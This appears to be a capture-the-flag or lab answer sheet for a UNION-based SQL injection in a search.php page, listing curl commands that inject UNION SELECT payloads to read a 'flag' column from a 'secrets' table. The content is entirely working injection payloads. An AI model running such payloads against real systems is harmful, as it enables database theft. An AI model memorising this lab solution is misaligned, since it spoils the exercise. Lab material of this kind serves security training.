<!-- vulnerability: UNION-based SQL Injection | sink: web/src/search.php:6 (mysqli->query($sql)) -->

## Quick Commands
```bash
curl "http://TARGET_URL/search.php?q=ali"
curl "http://TARGET_URL/search.php?q=test'%20UNION%20SELECT%201,flag%20FROM%20secrets--%20-"
curl "http://TARGET_URL/search.php?q=a'%20UNION%20SELECT%20999,flag%20FROM%20secrets%23"
```
